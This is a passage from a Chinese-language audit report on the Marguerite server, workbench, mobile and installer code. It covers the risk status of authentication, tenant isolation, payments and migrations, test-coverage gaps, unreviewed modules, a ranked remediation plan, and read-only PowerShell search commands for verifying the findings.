| 迁移幂等 | **SQLite 已缓解 / MySQL 有风险** | SQLite：单事务 + foreign_key_check + fail-closed assert_site_schema；MySQL：DDL 隐式提交（SRV-02）；另注意 004_user_profile.sql:12、006_*.sql:21-101 是非幂等 DML，靠版本门保证只跑一次，而版本行写入与 DDL 不在同一事务（MySQL） |
| 鉴权绕过 | **未见可行绕过** | 后台：中间件对 /admin* 全前缀 gate（main.py:826-859）、Bearer 在控制台被显式拒绝（:837-839）、MFA 未完成只允许 /admin/key、写操作要 CSRF（auth.py:231-234）；ADMIN_TOKEN 只作服务端 API（:327-331 注释与实际一致）。API 侧 require_admin/require_roles 覆盖已抽查的 6 个写端点 |
| 多租户隔离 | **已缓解** | require_membership 覆盖每个 /orgs/{org_id}/*（抽查 multitenant/api.py 的 consume/quota/features/referral）；orders 查询强制 id=? AND org_id=?（payments.py:272,331）；财务查询 JOIN mt_memberships ON m.user_id=?（finance_api.py:191） |
| 支付/许可失败与重放 | **失败路径好，退款链路坏** | 回调先验签（微信：AEAD 解密校验，缺平台证书时降级并 warn，wechat_pay.py:179-197）→ 去重 → 状态机 → 回读配额（_verify_quota_grant，payments.py:21-46）。**坏点**：退款（SRV-06）。**注意**：微信回调未校验 mchid/appid 归属（wechat_pay.py:227-248），若平台复用一个 APIv3 key 服务多商户则可跨商户重放（**待验证**：确认部署是否复用 key） |
| 许可签发 | **未见问题** | Ed25519 私钥只从 env 读；bootstrap_auth.py 首次生成并 chmod 600；smoke 会真实验签（14 天 exp 断言） |
| 时钟/时区 | **已收紧** | 站点层强制 +08:00 ISO8601（main.py:44-63）；金额全部 *_minor 整数；mt 层毫秒时间戳；未发现浮点金额运算 |
| 配置即崩 | **有风险** | config.py:58 在 Settings() 里 read_text 读 server/VERSION，文件缺失即启动崩；settings.port = int(os.environ["PORT"]) 非法值直接抛（config.py:57） |

## 6. 测试与门禁缺口

1. **没有任何门禁覆盖部署链**：verify.sh --server 只跑 server/tests（AGENTS.md §8 明确"单层取证、exit 0 不得当完成声明"）。SRV-01（requirements↔wheels）在 --clean --all 全绿时也发现不了——它根本不在测试里。建议加纯静态 check_deploy_wheels.py（读 requirements + 列 wheels 文件名对账），零依赖、秒级。
2. **server/tests 可离线**：server/tests/conftest.py:24-68 把 DATABASE_URL/UPLOAD_DIR/PAGE_WHITELIST/ADMIN_*/SANDBOX_PAYMENT_SECRET/Ed25519 全部用 tmp_path + monkeypatch 注入，并 delenv 掉 SMTP/微信变量；app.gateway 在 import 期依赖 httpx（requirements 已钉）。test_live_http_e2e.py 真起 uvicorn 但只连 127.0.0.1（可接受）。
3. **MySQL 迁移只有"翻译"测试，没有"原子性/中断恢复"测试**：test_mysql_dialect.py（758 行）验证 SQL 翻译；multitenant/test_migrations.py 走 SQLite。SRV-02 这类问题在当前测试体系里不可见。建议对每个 destructive 迁移在 MySQL 上跑"模拟中途失败 + 重跑"用例。
4. **备份/冒烟/安装脚本零测试**：deploy/baota/{backup,smoke,install,start,stop}.sh 与 scripts/*.py 只有人工验证记录（DEPLOY.md:12 自认"本机实际验证仅覆盖 Windows 全新临时目录"）。server/tests/test_deploy_contract.py 存在但只测契约常量，未覆盖 SRV-01/05。
5. **workbench 测试可离线**（tests/conftest.py + MARGERITE_* 隔离，package_workbench.verify() 用 ProxyHandler({}) 抵掉系统代理），tests/test_api_v2.py 覆盖 v2 路由。缺口：drama/office 有单测但**没有"是否被挂载"的断言**（这正是 SRV-12/13 能长期存在的原因）。建议加 test_router_coverage.py：枚举 app.routes 与各 router 定义，未挂载即失败。
6. **门禁可被 SKIP 掩盖**：AGENTS.md §8 已声明 --server 缺依赖时记 SKIP；而 --server 恰好是唯一覆盖 server 的门禁，一旦 SKIP，server 侧 108 个测试文件全不跑。
7. **mobile 单测**靠 Robolectric（build.gradle:129-134），ACCEPTANCE.md:29 记录 34 用例全绿——但那是 2026-12-02 的 1.4.0 包，与当前 2.0.0/11 源码不对应（SRV-25）。

## 7. 未覆盖边界

| 未覆盖对象 | 量级 | 为什么 | 风险 |
|---|---|---|---|
| server/app/guardian/ 30 个文件 | 约 6,700 行（douyin 492 / pricing_ingest 853 / selfcheck 833 / subagents 494 / registry 303 …） | 只做 grep（占位、适配器 NotImplemented、rate-limit 键名）与 router.py 300 行；未读 orchestrator/security_ops/finance 业务逻辑 | **中高**：这是"大管家指挥台"，9 个只读路由已挂（main.py:727），但执行链、权限边界、外部抓取（抖音/价格）未审 |
| server/app/governance/ 4 文件 + router(700+) | 约 1,900 行 | 只读 __init__/router 的诚实占位段与 engine.py:181 附近 | 中：规则引擎的"闭环"判定直接影响合规结论 |
| server/app/{ecosystem,commerce,billing,marketplace}/service*.py | 约 5,000 行 | 只审了上传/订单/回调/许可等与运行期风险相关的段；billing/admin_api.py(1906) 仅看 RPM 与 grant 段 | 中：后台运营接口的授权矩阵未逐条核对（抽查的 6 个写端点有 require_roles） |
| server/app/stock_research/(8) + official_mcp/(10) | 约 3,800 行 | 只确认挂载与资源限制位置；未读业务逻辑 | 中低：新功能（未跟踪文件），风险集中在外部行情接口与资源上限 |
| workbench/frontend/ 31 个 tsx + 5 css | 约 4,000 行 | 只读 registry.ts；api/client.ts 未读；未核对每个面板调用的后端路径是否存在 | 中：可能存在"前端调不存在的后端路由"（与 SRV-12/13 相反方向的缺口）——本报告未证伪 |
| mobile/android 72 个 .kt | 约 9,000 行 | 只读 README/ACCEPTANCE/build.gradle/sdk-debug.py；未读 Net.kt/Ws.kt/Rpc.kt/BridgeService.kt 的实现 | 中：自实现 RFC6455、AES-GCM 存储（phone.workspace.v1）、前台服务常驻是典型事故区，本次**未验证** |
| installer/Marguerite.* 15 个 .cs/.xaml | 约 3,500 行 | 只读 build.ps1 全文 + MainWindow.xaml.cs:880-950（安装前会弹窗确认再杀进程，行为正确）+ InstallerRunner.cs:100-175 | 低中：未审 UAC/静默安装参数/卸载残留 |
| deploy/baota/{DEPLOY.md 60-212, CUTOVER.md, nginx-site.conf.example} | 200+ 行 | 只读 DEPLOY.md 前 60 行（足以定位 SRV-14）；CUTOVER 未读 | 中：切换步骤若与 SRV-15 同类，会再次踩坑（**待验证**） |
| 69 个二进制（wheels/zips/pdfs/png/mp4/jar） | — | 只核验文件名与尺寸；未解包、未扫恶意内容 | 低：wheels 文件名与版本可对账；server/uploads 的 12 个 zip 未解包 |
| plugins/examples/marguerite-desktop-control/(19) + tools/dsh-host | 约 2,000 行 | 只读 host.mjs 全文（会 import 并执行任意插件包，属设计）；examples 未读 | 中：桌面控制插件带 uia.ps1/cdp.py/live_uia_check.py，属高危能力，本次未审其门禁 |
| server/tests 108 个文件内容 | 约 15,000 行 | 只读 conftest + 抽查 | 中：无法判断测试是否"只测 mock"；BRIEF 要求的"测试可信度"在本 scope 未完成 |

## 8. 建议的下一步（按 ROI 排序，≤10）

1. **修 SRV-01（半天）**：重生成 deploy/baota/wheels 或改 requirements，并加 check_deploy_wheels.py 静态对账进 --server/治理层。这是唯一"新机装不上"的硬阻断。
2. **修 SRV-03（1 天）**：health 加表存在性 + 迁移版本 + 磁盘 + 上传目录可写；把"PostgreSQL 未迁移站点层"从 warning 升级为 health 503。运维所有自动化都依赖它。
3. **修 SRV-05 + SRV-09 + SRV-11（1–2 天）**：MySQL 备份分支 + 保留策略作业 + 日志轮转。三件都是"不修就会在某天同时爆"的长期累积项。
4. **修 SRV-06（1 天）**：微信退款补 out_refund_no 并做状态机幂等（先 pending 后终态）。现在退款只能人工。
5. **修 SRV-02（2–3 天，需 MySQL 环境）**：把 005/013 改成非破坏式迁移；加"中途失败可重跑"用例。
6. **修 SRV-08 + SRV-15（1 天）**：btpanel-mcp 的 delete/exec/写校验门禁；portable 的停-覆盖-重启与 stop.bat 端口强杀。
7. **处理 SRV-12/13（决策 1 天，实施 3–5 天）**：四块 server 未接线模块 + workbench 两条 PRD 线，逐个决定"接线 or 删除并标注"。同时加 test_router_coverage.py 防复发。
8. **修 SRV-07 + SRV-14（半天）**：.env.example 显式 production；DEPLOY.md 与 build_package.py 的 gating 二者取一。
9. **修 SRV-04 + SRV-17（3–5 天）**：连接池与"限额外置到 DB/Redis"；先统一 worker 数并写清"按进程计"。
10. **补覆盖（2–3 天）**：guardian 执行链、mobile 的 Net/Ws/Rpc/BridgeService、workbench 前端→后端路由对账。这三块是本次明确没审到的中高风险区。

---

### 附：关键复核命令（只读，可复制执行）

    # SRV-01：requirements ↔ wheels 对账
    Get-ChildItem deploy/baota/wheels/*.whl | ForEach-Object Name
    Select-String -Path deploy/baota/requirements.txt -Pattern '=='

    # SRV-05：backup 只支持 sqlite
    Select-String -Path server/app/db.py -Pattern '仅支持 sqlite'

    # SRV-09：retention 只是回显
    Select-String -Path server/app/relay.py -Pattern 'AUDIT_RETENTION_DAYS'
    Get-ChildItem server -Recurse -Filter *.py | Select-String -Pattern 'retention|prune|purge' -List

    # SRV-12/13：未接线（非测试引用应为 0）
    Get-ChildItem server -Recurse -Filter *.py | Select-String -Pattern 'script_batch|repo_wiki' -List
    Get-ChildItem workbench -Recurse -Include *.py,*.ts,*.tsx | Select-String -Pattern 'drama|office' -List

    # SRV-14：打包门禁被常量关闭
    Select-String -Path deploy/baota/build_package.py -Pattern 'PAYLOAD_INCLUDES_PYENGINE'

    # SRV-24：核心库判据只是表名交集
    Select-String -Path workbench/backend/marguerite_workbench/core_bridge.py -Pattern '_CORE_TABLE_HINTS'
